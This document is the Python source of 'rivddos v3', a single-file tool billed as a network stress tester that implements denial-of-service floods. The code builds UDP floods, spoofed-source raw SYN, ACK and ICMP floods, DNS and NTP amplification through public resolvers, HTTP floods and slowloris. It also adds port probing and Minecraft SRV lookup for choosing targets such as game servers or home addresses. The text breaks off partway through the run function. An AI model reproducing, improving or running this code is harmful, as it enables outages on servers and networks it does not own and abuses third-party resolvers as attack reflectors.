#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""rivddos v3 — single-file, stdlib-only network stress tester.

Georgian UI, blue-purple neon palette, honest metrics.
Python 3.9+, Windows and Linux.
"""
from __future__ import annotations

import argparse
import ctypes
import ipaddress
import os
import random
import re
import signal
import socket
import ssl
import struct
import sys
import time
import multiprocessing as mp
from threading import Thread

VERSION = "3.0.0"
IS_WIN = os.name == "nt"
CORES = os.cpu_count() or 4
MTU = 1472
MAX_SIZE = 65507
SND_BUF = 4 << 20
RING_RAW = 512
RING_PORTS = 4096
RAW_VECTORS = ("syn", "ack", "icmp")
AMP_VECTORS = ("dns", "ntp")
L7_VECTORS = ("http", "https", "slowloris")
UNREACH_CODES = {101, 110, 113, 10050, 10051, 10060, 10065}
PROBE_PORTS = (21, 22, 25, 53, 80, 110, 143, 443, 465, 587, 993, 995,
               11211, 123, 19132, 25565, 3306, 3389, 3478, 5000, 5120,
               5432, 6379, 8080, 8443)
REFLECTORS = ("8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9",
              "149.112.112.112", "208.67.220.220", "208.67.222.220",
              "208.67.222.222", "8.26.56.26", "8.20.247.20", "64.6.64.6",
              "66.218.64.66", "66.218.64.74", "74.82.42.42",
              "84.200.69.80", "84.200.70.40", "156.154.70.1",
              "156.154.71.1", "195.130.130.130")
UA_POOL = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
)
PATH_POOL = ("/", "/index.html", "/robots.txt", "/favicon.ico",
             "/api", "/status", "/login", "/admin", "/test", "/wp-admin")

# ---------------------------------------------------------------- colours

BANNER = (
    "██████╗ ██╗██╗   ██╗██████╗ ██████╗  ██████╗ ███████╗",
    "██╔══██╗██║██║   ██║██╔══██╗██╔══██╗██╔═══██╗██╔════╝",
    "██████╔╝██║██║   ██║██║  ██║██║  ██║██║   ██║███████╗",
    "██╔══██╗██║╚██╗ ██╔╝██║  ██║██║  ██║██║   ██║╚════██║",
    "██║  ██║██║ ╚████╔╝ ██████╔╝██████╔╝╚██████╔╝███████║",
    "╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝",
)
TAGLINE = "rivddos v" + VERSION + " · single file · stdlib only"


class C:
    on = False


def _paint(t, code):
    return f"\033[{code}m{t}\033[0m" if C.on else t


def c(text, code):
    return _paint(str(text), code)


CYAN = "38;2;80;220;255"
BLUE = "38;2;60;140;255"
PURPLE = "38;2;170;80;255"
VIOLET = "38;2;220;140;255"
DIM = "2"
BOLD = "1"


def setup_color(force_off=False):
    C.on = (not force_off) and sys.stdout.isatty() \
        and not os.environ.get("NO_COLOR")
    if C.on and IS_WIN:
        try:
            k = ctypes.windll.kernel32
            h = k.GetStdHandle(-11)
            mode = ctypes.c_uint32()
            if k.GetConsoleMode(h, ctypes.byref(mode)):
                k.SetConsoleMode(h, mode.value | 0x0004)
        except Exception:
            C.on = False


def set_title(title):
    try:
        if IS_WIN:
            ctypes.windll.kernel32.SetConsoleTitleW(title)
        else:
            sys.stdout.write(f"\033]0;{title}\033\\")
            sys.stdout.flush()
    except Exception:
        pass


def cursor_hide():
    if C.on:
        sys.stdout.write("\033[?25l")
        sys.stdout.flush()


def cursor_show():
    if C.on:
        sys.stdout.write("\033[?25h")
        sys.stdout.flush()


def banner():
    n = max(len(l) for l in BANNER)
    c1, c2 = (0, 180, 255), (170, 60, 255)
    print()
    for line in BANNER:
        if not C.on:
            print(line)
            continue
        out = []
        for i, ch in enumerate(line):
            if ch == " ":
                out.append(" ")
                continue
            t = i / max(n - 1, 1)
            r = int(c1[0] + (c2[0] - c1[0]) * t)
            g = int(c1[1] + (c2[1] - c1[1]) * t)
            b = int(c1[2] + (c2[2] - c1[2]) * t)
            out.append(f"\033[38;2;{r};{g};{b}m{ch}")
        print("".join(out) + "\033[0m")
    print(c(TAGLINE, DIM))
    print()


# ---------------------------------------------------------------- UI helpers

def ask(prompt, default=""):
    try:
        v = input(prompt).strip()
    except EOFError:
        return default
    return v if v != "" else default


def ask_int(prompt, default, lo, hi):
    v = ask(prompt, default=str(default))
    try:
        n = int(v)
    except ValueError:
        return default
    return max(lo, min(hi, n))


def center(text):
    try:
        w = os.get_terminal_size().columns
    except OSError:
        return text
    return "\n".join(" " * max(0, (w - len(l)) // 2) + l for l in text.split("\n"))


def fmt(n):
    if n >= 1000000:
        return f"{n / 1000000:.2f}M"
    if n >= 1000:
        return f"{n / 1000:.1f}k"
    return str(n)


PORT_LEGEND = (
    "  22 ssh · 25 smtp · 53 dns · 80 http · 443 https · 123 ntp\n"
    "  3306 mysql · 3389 rdp · 5120 minecraft-java(custom) · 5432 postgres\n"
    "  6379 redis · 8080 alt-http · 11211 memcached · 19132 bedrock(udp)\n"
    "  25565 minecraft-java · 27015 goldsrc · 27017 mongo · 3478 stun(udp)"
)

HELP_PANEL = (
    "  ── VECTORS ─────────────────────────────────────────────\n"
    "  udp        L4   open UDP port, or a home address (all closed)\n"
    "  udp-all    L4   random port per packet — NAT table pressure\n"
    "  syn        L4*  TCP SYN — Java Minecraft, open TCP service\n"
    "  ack        L4*  TCP ACK — around a stateful firewall\n"
    "  icmp       L3*  echo — pressure the host's reply path\n"
    "  dns        AMP  DNS reflectors (:53)\n"
    "  ntp        AMP  NTP monlist (:123) — disabled on many servers\n"
    "  http       L7   the server's working path, open 80/8080\n"
    "  https      L7   same over 443/8443, with TLS\n"
    "  slowloris  L7   held connections — for few-thread servers\n"
    "  (* needs root / Administrator)\n"
    + PORT_LEGEND
)


def suggest_vector(port):
    if port in (80, 443, 8080, 8443):
        return "http"
    if port in (25565, 27015, 3478, 11211, 19132, 5000, 5120, 25575):
        if port in (5120, 25575):
            return "syn"
        return "udp"
    if port in (22, 3306, 6379, 3389, 5432, 27017):
        return "syn"
    return "udp"


def clear_lines(n):
    if C.on:
        sys.stdout.write(f"\033[{n}A\033[J")
        sys.stdout.flush()


# ---------------------------------------------------------------- target parsing

class Target:
    def __init__(self):
        self.addr = None          # string usable in socket calls
        self.addr6 = None         # IPv6 literal when family is 6
        self.family = socket.AF_INET
        self.port = None          # int or None
        self.host = None          # original hostname (for SNI)
        self.is_host = False
        self.addrs = None         # list[str] when CIDR (rotate per packet)
        self.label = ""


def parse_target(raw):
    t = Target()
    raw = raw.strip().strip('"').strip("'")
    if not raw:
        return None
    if "/" in raw and not raw.startswith("["):
        try:
            net = ipaddress.ip_network(raw, strict=False)
        except ValueError:
            return None
        if net.num_addresses > 4096:
            print(c(" CIDR too large (max 4096 addresses).", CYAN))
            return None
        t.addrs = [str(x) for x in net.hosts()[:4096]]
        t.addr = t.addrs[0]
        t.family = socket.AF_INET6 if net.version == 6 else socket.AF_INET
        t.label = raw
        return t
    m = re.match(r"^\[(.+)\](?::(\d+))?$", raw)
    if m:
        ip, p = m.group(1), m.group(2)
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            return None
        t.addr = ip
        t.addr6 = ip
        t.family = socket.AF_INET6
        t.port = int(p) if p else None
        t.label = ip + (":" + p if p else "")
        return t
    if ":" in raw and raw.count(":") == 1:
        h, p = raw.rsplit(":", 1)
        try:
            port = int(p)
        except ValueError:
            return None
        raw = h
        t.port = port
    if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", raw):
        try:
            ipaddress.ip_address(raw)
        except ValueError:
            return None
        t.addr = raw
        t.label = raw
        return t
    if ":" in raw:
        try:
            ipaddress.ip_address(raw)
        except ValueError:
            return None
        t.addr = raw
        t.addr6 = raw
        t.family = socket.AF_INET6
        t.label = raw
        return t
    # hostname
    t.host = raw
    t.is_host = True
    t.label = raw
    return t


def resolve(t: Target):
    if t.addr:
        return True
    infos = None
    for fam in (socket.AF_INET, socket.AF_INET6):
        try:
            infos = socket.getaddrinfo(t.host, 0, fam, socket.SOCK_STREAM)
        except socket.gaierror:
            continue
        if infos:
            break
    if not infos:
        print(c(f" hostname cannot be resolved: {t.host}", CYAN))
        return False
    t.addr = infos[0][4][0]
    t.family = infos[0][0]
    if t.family == socket.AF_INET6:
        t.addr6 = t.addr
    print(c(f"  {t.host} → {t.addr}", DIM))
    return True


# ---------------------------------------------------------------- SRV lookup

def _resolvers():
    try:
        for line in open("/etc/resolv.conf"):
            if line.startswith("nameserver "):
                return [line.split()[1]]
    except OSError:
        pass
    return ["8.8.8.8", "1.1.1.1"]


def _dns_read_name(buf, pos):
    labels = []
    jumped_to = None
    n = len(buf)
    while pos < n:
        b = buf[pos]
        if b & 0xC0:
            if jumped_to is None:
                jumped_to = pos + 2
            if pos + 1 >= n:
                return None
            pos = (b & 0x3F) | (buf[pos + 1] << 8)
            continue
        if b == 0:
            break
        labels.append(buf[pos + 1:pos + 1 + b].decode("latin1"))
        pos += 1 + b
    if jumped_to is not None:
        return ".".join(labels), jumped_to
    return ".".join(labels), pos + 1


def _dns_query(name, qtype, timeout=1.5):
    tid = random.randint(0, 65535)
    qname = b"".join(bytes([len(p)]) + p.encode("latin1")
                     for p in name.split(".")) + b"\x00"
    pkt = struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0) + qname \
        + struct.pack("!HH", qtype, 1)
    for r in _resolvers():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        try:
            s.sendto(pkt, (r, 53))
            data = s.recvfrom(4096)[0]
        except OSError:
            s.close()
            continue
        s.close()
        if len(data) < 12:
            continue
        _tid, flags, qd, an, _ns, _ar = struct.unpack("!HHHHHH", data[:12])
        if _tid != tid or an == 0:
            continue
        pos = 12
        for _ in range(qd):
            _nm, pos = _dns_read_name(data, pos) or (None, len(data))
            pos += 4
        for _ in range(an):
            _nm, pos = _dns_read_name(data, pos) or (None, len(data))
            rtype, rclass, _ttl, rdlen = struct.unpack("!HHIH", data[pos:pos + 10])
            pos += 10
            rdata = data[pos:pos + rdlen]
            pos += rdlen
            if rtype == 33 and len(rdata) >= 12:
                pri, port, _w = struct.unpack("!HHH", rdata[:6])
                tname, _ = _dns_read_name(rdata, 6) or (None, 0)
                if tname:
                    return tname, port, pri
    return None


def lookup_srv(host):
    for qname in (f"_minecraft._tcp.{host}", f"_minecraft._udp.{host}"):
        r = _dns_query(qname, 33)
        if r:
            tname, port, pri = r
            print(c(f"  SRV: {qname} → {tname}:{port} (pri {pri})", CYAN))
            return tname, port
    return None


# ---------------------------------------------------------------- probe

def probe_ports(addr, ports, timeout=0.35):
    results = {}

    def hit(p):
        try:
            s = socket.create_connection((addr, p), timeout=timeout)
            s.close()
            results[p] = True
        except OSError:
            results[p] = False

    threads = [Thread(target=hit, args=(p,), daemon=True) for p in ports]
    for th in threads:
        th.start()
    for th in threads:
        th.join(timeout=timeout + 1.0)
    return results


def run_probe(t: Target, user_port, timeout=0.35):
    addr = t.addr if t.addr else (t.host or t.addr)
    ports = [p for p in PROBE_PORTS if t.family == socket.AF_INET or p < 65536]
    if user_port and user_port not in ports:
        ports.append(user_port)
    print(c(" probe check (0.35 s per port, parallel)…", DIM))
    res = probe_ports(addr, ports, timeout)
    open_p = [p for p in ports if res.get(p)]
    closed_p = [p for p in ports if not res.get(p)]
    if open_p:
        print(c("  open: " + ", ".join(map(str, open_p)), CYAN))
    else:
        print(c("  no open ports — all are closed", CYAN))
    print(c(f"  closed: {len(closed_p)} ports", DIM))
    return open_p


# ---------------------------------------------------------------- packet builders

def _cksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


def build_tcp_pkt(dst, dport, flags, spoof=True):
    sport = random.randint(1024, 65535)
    seq = random.getrandbits(32)
    ack = random.getrandbits(32) if flags & 0x10 else 0
    d = socket.inet_aton(dst)
    if spoof:
        s = socket.inet_aton("%d.%d.%d.%d" % (
            random.randint(1, 254), random.randint(0, 255),
            random.randint(0, 255), random.randint(1, 254)))
    else:
        s = b"\x00\x00\x00\x00"
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, ack,
                      5 << 4, flags, 65535, 0, 0)
    ph = s + d + struct.pack("!BBH", 0, 6, len(tcp))
    ck = _cksum(ph + tcp)
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, ack,
                      5 << 4, flags, 65535, ck, 0)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, len(tcp) + 20,
                     random.randint(0, 65535), 0, 64, 6, 0, s, d)
    return ip + tcp


def build_icmp(dst, plen):
    pid = os.getpid() & 0xFFFF
    seq = random.randint(0, 65535)
    pay = os.urandom(max(8, min(plen - 8, 512)))
    hdr = struct.pack("!BBHHH", 8, 0, 0, pid, seq)
    data = hdr + pay
    if len(data) % 2:
        data += b"\x00"
    ck = _cksum(data)
    return struct.pack("!BBHHH", 8, 0, ck, pid, seq) + pay


def build_dns_query():
    tid = random.randint(0, 65535)
    parts = [str(random.randint(10000, 99999))]
    for _ in range(random.randint(1, 3)):
        parts.append("".join(random.choices(
            "abcdefghijklmnopqrstuvwxyz0123456789",
            k=random.randint(3, 10))))
    parts.append(random.choice(("com", "net", "org", "io", "ge")))
    name = ".".join(parts)
    qname = b"".join(bytes([len(p)]) + p.encode()
                     for p in name.split(".")) + b"\x00"
    return struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0) \
        + qname + struct.pack("!HH", 255, 1)


def build_raw_ring(vector, dst, port, size):
    if vector == "syn":
        return [build_tcp_pkt(dst, port, 0x02) for _ in range(RING_RAW)]
    if vector == "ack":
        return [build_tcp_pkt(dst, port, 0x10) for _ in range(RING_RAW)]
    if vector == "icmp":
        return [build_icmp(dst, size) for _ in range(RING_RAW)]
    return None


def build_amp_ring(vector, amp_target):
    ntp = b"\x17\x00\x03\x2a" + b"\x00" * 228
    ring = []
    for _ in range(RING_RAW):
        if vector == "dns":
            if amp_target:
                dst, port = amp_target, 53
            else:
                dst, port = random.choice(REFLECTORS), 53
            ring.append((build_dns_query(), dst, port))
        else:
            if amp_target:
                dst, port = amp_target, 123
            else:
                dst, port = random.choice(REFLECTORS), 123
            ring.append((ntp, dst, port))
    return ring


# ---------------------------------------------------------------- kernel tx drops

def kernel_tx_drops():
    if not IS_WIN:
        try:
            ip_od = udp_sb = 0
            for line in open("/proc/net/snmp"):
                f = line.split()
                if not f:
                    continue
                # first line of each block holds words, second holds numbers
                if f[0] == "Ip:" and len(f) > 11:
                    try:
                        ip_od = int(f[11])  # Ip OutDiscards
                    except ValueError:
                        pass
                elif f[0] == "Udp:" and len(f) > 5:
                    try:
                        udp_sb = int(f[6])  # Udp SndbufErrors
                    except ValueError:
                        pass
            return ip_od + udp_sb
        except OSError:
            return None
    try:
        iphlpapi = ctypes.windll.iphlpapi
        buf = (ctypes.c_byte * 65536)()
        ret = iphlpapi.GetIpStatistics(ctypes.byref(buf))
        if ret != 0:
            return None
        n = ctypes.c_uint32.from_buffer(buf, 0).value
        total = 0
        for i in range(n):
            off = 4 + i * 144
            total += ctypes.c_uint32.from_buffer(buf, off + 136).value
        return total
    except Exception:
        return None


# ---------------------------------------------------------------- raw capability

def raw_available():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.close()
        return True
    except OSError:
        return False


# ---------------------------------------------------------------- mmsg (Linux, opt-in)

class _Iovec(ctypes.Structure):
    _fields_ = [("iov_base", ctypes.c_void_p), ("iov_len", ctypes.c_size_t)]


class _MsgHdr(ctypes.Structure):
    _fields_ = [
        ("msg_name", ctypes.c_void_p), ("msg_namelen", ctypes.c_int),
        ("msg_iov", ctypes.c_void_p), ("msg_iovlen", ctypes.c_size_t),
        ("msg_control", ctypes.c_void_p),
        ("msg_controllen", ctypes.c_size_t), ("msg_flags", ctypes.c_uint),
    ]


class _MMsgHdr(ctypes.Structure):
    _fields_ = [("msg_hdr", _MsgHdr), ("msg_len", ctypes.c_uint)]


def make_mmsg():
    if IS_WIN or sys.platform != "linux":
        return None
    try:
        lib = ctypes.CDLL("libc.so.6", use_errno=True)
        if not hasattr(lib, "sendmmsg"):
            return None
        return lib
    except OSError:
        return None


def mmsg_send(lib, fd, payload, sa16, count=64):
    iovecs = (_Iovec * count)()
    msgs = (_MMsgHdr * count)()
    pb = ctypes.c_char_p(payload)
    sa = (ctypes.c_char * 16).from_buffer_copy(sa16)
    for i in range(count):
        iovecs[i] = _Iovec(ctypes.cast(pb, ctypes.c_void_p), len(payload))
        m = msgs[i].msg_hdr
        m.msg_name = ctypes.cast(sa, ctypes.c_void_p)
        m.msg_namelen = 16
        m.msg_iov = ctypes.cast(iovecs, ctypes.c_void_p)
        m.msg_iovlen = 1
        m.msg_control = None
        m.msg_controllen = 0
        m.msg_flags = 0
        msgs[i].msg_len = 0
    try:
        cnt = lib.sendmmsg(fd, msgs, count, 0)
    except Exception:
        return -1
    return cnt if cnt is not None else -1


# ---------------------------------------------------------------- L4 worker

def worker_l4(spec, counters, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    (addr, vector, size, streams, kpps, seed, payload, port_ring,
     ring, mode, dst_port, mmsg_on, mmsg_batch) = spec
    random.seed(seed)
    ok = ref = unreach = drop = err = 0
    lok = lref = lun = ldrop = lerr = 0
    last_flush = time.monotonic()

    def flush():
        nonlocal lok, lref, lun, ldrop, lerr, last_flush
        if lok or lref or lun or ldrop or lerr:
            with counters[0].get_lock():
                counters[0].value += lok
                counters[1].value += lref
                counters[2].value += lun
                counters[3].value += ldrop
                counters[4].value += lerr
            lok = lref = lun = ldrop = lerr = 0
            last_flush = time.monotonic()

    connected = (vector == "udp" and mode == "plain"
                 and port_ring is None and bool(dst_port))
    socks = []
    for _ in range(streams):
        try:
            if vector in ("syn", "ack"):
                sk = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                   socket.IPPROTO_TCP)
                sk.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            elif vector == "icmp":
                sk = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                   socket.IPPROTO_ICMP)
            else:
                sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM,
                                   socket.IPPROTO_UDP)
            sk.setblocking(False)
            sk.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SND_BUF)
            if connected:
                if IS_WIN:
                    try:
                        sk.ioctl(0x80046D32, bytes(4))  # SIO_UDP_CONNRESET=0
                    except OSError:
                        pass
                try:
                    sk.connect((addr, dst_port))
                except OSError:
                    connected = False
            socks.append(sk)
        except OSError:
            pass
    if not socks:
        stop.value = True
        return

    mmsg_lib = make_mmsg() if (mmsg_on and mode == "plain"
                               and port_ring is None) else None
    sa16 = None
    if mmsg_lib:
        sa16 = struct.pack("!HH4s8x", socket.AF_INET, dst_port,
                           socket.inet_aton(addr))

    cursor = 0
    cap_t = time.monotonic()
    cap_sent = 0

    while not stop.value:
        for sk in socks:
            if mmsg_lib and sa16 is not None:
                cnt = mmsg_send(mmsg_lib, sk.fileno(), payload, sa16,
                                mmsg_batch)
                if cnt < 0:
                    mmsg_lib = None
                else:
                    lok += cnt
                    cap_sent += cnt
                    cursor += 1
                    flush_every = cnt >= 512
                    if flush_every:
                        flush()
                    continue
            try:
                if mode == "plain":
                    if connected:
                        sk.send(payload)
                    elif port_ring is None:
                        sk.sendto(payload, (addr, dst_port))
                    else:
                        p = port_ring[cursor % len(port_ring)]
                        cursor += 1
                        sk.sendto(payload, (addr, p))
                elif mode == "raw":
                    sk.sendto(ring[cursor % len(ring)], (addr, 0))
                    cursor += 1
                else:  # triplet
                    pkt, a, p = ring[cursor % len(ring)]
                    cursor += 1
                    sk.sendto(pkt, (a, p))
                lok += 1
                cap_sent += 1
            except BlockingIOError:
                ldrop += 1
            except (ConnectionRefusedError, ConnectionResetError):
                lref += 1
            except OSError as e:
                code = getattr(e, "winerror", None)
                if code is None:
                    code = e.errno
                if code in UNREACH_CODES:
                    lun += 1
                else:
                    lerr += 1
                    try:
                        socks[socks.index(sk)] = _replace_socket(vector)
                    except OSError:
                        pass
        if lok + lref + lun + ldrop + lerr >= 8192:
            flush()
        elif time.monotonic() - last_flush >= 0.25:
            flush()
        if kpps:
            now = time.monotonic()
            dt = now - cap_t
            if dt >= 0.2:
                limit = kpps * 1000 * dt
                if cap_sent > limit:
                    time.sleep(min((cap_sent - limit) / (kpps * 1000), 0.5))
                cap_t = now
                cap_sent = 0


def _replace_socket(vector):
    if vector in ("syn", "ack"):
        sk = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                           socket.IPPROTO_TCP)
        sk.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    elif vector == "icmp":
        sk = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                           socket.IPPROTO_ICMP)
    else:
        sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM,
                           socket.IPPROTO_UDP)
    sk.setblocking(False)
    sk.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SND_BUF)
    return sk


# ---------------------------------------------------------------- L7 worker

def _build_reqs(host):
    reqs = []
    for p in PATH_POOL:
        for ua in UA_POOL:
            reqs.append(
                ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                 "Accept: */*\r\nConnection: close\r\n\r\n" % (p, host, ua))
                .encode())
    return reqs


def worker_l7(spec, counters, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    (addr, port, vector, streams, timeout, seed, reqs, use_tls, host) = spec
    random.seed(seed)
    lok = lref = lun = ldrop = lerr = 0
    last_flush = time.monotonic()

    def flush():
        nonlocal lok, lref, lun, ldrop, lerr, last_flush
        if lok or lref or lun or ldrop or lerr:
            with counters[0].get_lock():
                counters[0].value += lok
                counters[1].value += lref
                counters[2].value += lun
                counters[3].value += ldrop
                counters[4].value += lerr
            lok = lref = lun = ldrop = lerr = 0
            last_flush = time.monotonic()

    def make_conn():
        try:
            sk = socket.create_connection((addr, port), timeout=timeout)
        except (ConnectionRefusedError, ConnectionResetError):
            return None, "ref"
        except socket.timeout:
            return None, "unreach"
        except OSError:
            return None, "err"
        if use_tls:
            try:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sk = ctx.wrap_socket(
                    sk,
                    server_hostname=host if (host and not _is_ip(host)) else None)
            except (ssl.SSLError, OSError):
                try:
                    sk.close()
                except OSError:
                    pass
                return None, "err"
        try:
            sk.settimeout(timeout)
        except OSError:
            pass
        return sk, "ok"

    def _is_ip(s):
        try:
            ipaddress.ip_address(s)
            return True
        except ValueError:
            return False

    conns = []
    for _ in range(streams):
        sk, kind = make_conn()
        conns.append(sk)
        if kind == "ref":
            lref += 1
        elif kind == "unreach":
            lun += 1
        elif kind == "err":
            lerr += 1

    cursor = 0
    if vector == "slowloris":
        open_b = ("GET / HTTP/1.1\r\nHost: %s\r\n" % host).encode()
        n = 0
        while not stop.value:
            for i, sk in enumerate(conns):
                if sk is None:
                    sk2, kind = make_conn()
                    conns[i] = sk2
                    if kind == "ref":
                        lref += 1
                    elif kind == "unreach":
                        lun += 1
                    elif kind == "err":
                        lerr += 1
                    continue
                try:
                    if n % streams == 0:
                        sk.sendall(open_b)
                    else:
                        sk.sendall(b"X-%d: 0\r\n" % (n % 1000))
                    lok += 1
                    n += 1
                except (ssl.SSLError, OSError):
                    lerr += 1
                    sk2, kind = make_conn()
                    for i, s in enumerate(conns):
                        if s is sk:
                            conns[i] = sk2
                            break
                    if kind == "ref":
                        lref += 1
                    elif kind == "unreach":
                        lun += 1
            time.sleep(1.5)
            if lok + lref + lun + lerr >= 256 or time.monotonic() - last_flush >= 1:
                flush()
        flush()
        for sk in conns:
            if sk:
                try:
                    sk.close()
                except OSError:
                    pass
        return

    while not stop.value:
        for i, sk in enumerate(conns):
            if sk is None:
                sk2, kind = make_conn()
                conns[i] = sk2
                if kind == "ref":
                    lref += 1
                elif kind == "unreach":
                    lun += 1
                elif kind == "err":
                    lerr += 1
                continue
            req = reqs[cursor % len(reqs)]
            cursor += 1
            try:
                sk.sendall(req)
                try:
                    sk.recv(1)
                except socket.timeout:
                    pass
                except (ssl.SSLError, OSError):
                    pass
                lok += 1
                try:
                    sk.close()
                except OSError:
                    pass
                conns[i] = None
            except (ConnectionResetError, ConnectionAbortedError,
                    BrokenPipeError, ssl.SSLError, OSError):
                lerr += 1
                try:
                    sk.close()
                except OSError:
                    pass
                conns[i] = None
        if lok + lref + lun + ldrop + lerr >= 256:
            flush()
        elif time.monotonic() - last_flush >= 0.5:
            flush()
    flush()
    for sk in conns:
        if sk:
            try:
                sk.close()
            except OSError:
                pass


# ---------------------------------------------------------------- run

def verdict(ok, ref, unreach, drop, err, elapsed, vector="udp"):
    tot = ok + ref + unreach + drop + err
    if tot < 16:
        return "○ starting", DIM
    # 1) local send buffers full — our side is the cap, not the target
    if drop > 0.5 * tot:
        return "● degraded — local buffers full, lower pool or size", VIOLET
    # 2) target actively refusing
    if (ref + unreach) > 0.5 * tot:
        return "✕ failing — majority refused (closed port / firewall)", RED
    if ok == 0:
        return "✕ failing — nothing lands", RED
    acks = vector in L7_VECTORS  # L7 gives positive feedback; UDP/raw do not
    # 3) nothing came back
    if (ref + unreach) == 0:
        if acks:
            return "● healthy — requests landing", CYAN
        return "● silent — packets leaving, no feedback channel", VIOLET
    # 4) mostly landing, some refused
    if ok > 0.90 * tot:
        return "● healthy — mostly landing, some refused", CYAN
    # 5) heavy loss
    if ok > 0.50 * tot:
        return "● flaky — many refused / lost", "38;2;180;140;255"
    return "✕ failing — almost nothing lands", RED


_DRAW = {"w": 0, "started": False}


def draw(mbps, pps, elapsed, total_bytes, peak, ok, ref, unreach,
         drop, err, vtext, vcol, kpps, kern_drop, allports=False):
    peak_m = max(1.0, peak)
    filled = int(30 * min(1.0, mbps / (peak_m * 4)))
    bar = "█" * filled + "░" * (30 - filled)
    mm, ss = divmod(int(elapsed), 60)
    gb = total_bytes / 1000000000
    local_note = " · local" if (kpps is None and mbps > 800) else ""
    l1 = "  %9.1f Mb/s %s  %7s pps sent%s" % (
        mbps, c(bar, BLUE), fmt(pps), local_note)
    refv = "n/a" if allports else fmt(ref)
    l2 = "  %02d:%02d · total %6.2f Gb · peak %6s · ok %6s · ref %5s · " \
         "unreach %5s · drop %5s · err %4s  %s" % (
             mm, ss, gb, fmt(peak), fmt(ok), refv, fmt(unreach),
             fmt(drop), fmt(err), c(vtext, vcol))
    if allports:
        l2 += " · ref n/a (no ICMP feedback on all-ports)"
    if not allports and (ok + ref + unreach + drop + err) > 1000 \
            and drop > 0.5 * (ok + ref + unreach + drop + err):
        l2 += " · hint: lower --pool or --size"
    if kpps is not None:
        l2 += "  · cap %dk pps ≈ %d Mbit/s" % (kpps, kpps * 12)
    l2 += "  · kern-drop %s" % (
        fmt(kern_drop) if kern_drop is not None else "n/a")
    w = max(_DRAW["w"], len(l1), len(l2))
    _DRAW["w"] = w
    l1p = l1 + " " * max(0, w - len(l1))
    l2p = l2 + " " * max(0, w - len(l2))
    if _DRAW["started"] and sys.stdout.isatty():
        sys.stdout.write("\033[1A")
    sys.stdout.write("\r" + l1p + "\n" + l2p)
    _DRAW["started"] = True
    sys.stdout.flush()


def run(args, t, vector, port, size, streams, processes, kpps,
        timeout, amp_target):
    if vector in RAW_VECTORS and not raw_available():
        print(c("  syn off — run the terminal as Administrator", CYAN))
        vector = "udp"

    ipv6 = t.family == socket.AF_INET6
    dst = t.addr
    if vector in AMP_VECTORS and not amp_target and ipv6:
        print(c("  amplification is IPv4 only — enabling direct.", CYAN))
        amp_target = dst

    specs = []
    counters = [mp.Value("q", 0) for _ in range(5)]
    stop = mp.Value("b", False)
    if vector in L7_VECTORS:
        reqs = _build_reqs(t.host or dst)
        use_tls = vector == "https"
        for i in range(processes):
            specs.append((dst, port, vector, streams, timeout,
                          random.randrange(1 << 30), reqs, use_tls,
                          t.host or dst))
        procs = [mp.Process(target=worker_l7,
                            args=(sp, counters, stop), daemon=True)
                 for sp in specs]
    else:
        if vector in ("udp", "udp-all"):
            payload = os.urandom(size)
            pring = None
            if port is None or vector == "udp-all":
                pring = [random.randint(1, 65535) for _ in range(RING_PORTS)]
            mode = "plain"
            ring = None
            dport = port if port is not None and vector != "udp-all" else 0
        elif vector in RAW_VECTORS:
            payload = b""
            pring = None
            ring = build_raw_ring(vector, dst, port, size)
            mode = "raw"
            dport = 0
        else:  # amp
            payload = b""
            pring = None
            ring = build_amp_ring(vector, amp_target)
            mode = "triplet"
            dport = 0
        mmsg_on = args.mmsg and vector in ("udp",) and port is not None
        for i in range(processes):
            off = i * 7919
            specs.append((dst, vector, size, streams, kpps,
                          random.randrange(1 << 30), payload,
                          (pring or [1])[off % max(len(pring or [1]), 1):] +
                          (pring or [1])[:off % max(len(pring or [1]), 1)],
                          ring, mode, dport, mmsg_on, 64))
        procs = [mp.Process(target=worker_l4,
                            args=(sp, counters, stop), daemon=True)
                 for sp in specs]

    print()
    print(c("  starting: %s -> %s:%s  (%d process x %d stream)" % (
        vector, dst, port if port else "all", processes, streams), BOLD))
    for p in procs:
        p.start()

    start = time.monotonic()
    kbase = kernel_tx_drops()
    peak = 0.0
